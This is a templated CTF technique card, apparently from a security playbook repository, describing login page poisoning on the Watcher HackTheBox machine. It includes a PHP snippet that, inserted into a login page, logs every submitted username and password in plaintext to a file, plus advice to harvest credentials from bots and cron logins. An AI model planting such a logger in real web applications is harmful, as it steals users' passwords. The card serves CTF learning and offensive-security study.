# CTF Web - OAuth, SAML & Infrastructure Auth Attacks - Login Page Poisoning for Credential Harvesting (Watcher HTB)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-350D861F6FD364A2`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-infra.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-infra.md#login-page-poisoning-for-credential-harvesting-watcher-htb
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Injects a credential logger into the web app login page to capture plaintext passwords: Wait for automated logins (bots, cron scripts). Check audit logs for frequently-logging-in users — they likely have hardcoded credentials you can harvest.

## Concept

Apply the documented Login Page Poisoning for Credential Harvesting (Watcher HTB) technique when a challenge shows the same pattern.

## Objective

Apply the documented Login Page Poisoning for Credential Harvesting (Watcher HTB) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- Injects a credential logger into the web app login page to capture plaintext passwords: Wait for automated logins (bots, cron scripts). Check audit logs for frequently-logging-in u
- Login Page Poisoning for Credential Harvesting (Watcher HTB)

## Phases

### analysis: Recognize Login Page Poisoning for Credential Harvesting (Watcher HTB)

Injects a credential logger into the web app login page to capture plaintext passwords: Wait for automated logins (bots, cron scripts). Check audit logs for frequently-logging-in users — they likely have hardcoded credentials you can harvest.

### exploitation: Login Page Poisoning for Credential Harvesting (Watcher HTB)

Apply the documented login page poisoning for credential harvesting (watcher htb) technique with challenge-specific parameters and inspect the result.

```php
// Add after successful login check in index.php:
$f = fopen('/dev/shm/creds.txt', 'a+');
fputs($f, "{$_POST['name']}:{$_POST['password']}\n");
fclose($f);
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-infra.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-infra.md#login-page-poisoning-for-credential-harvesting-watcher-htb

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
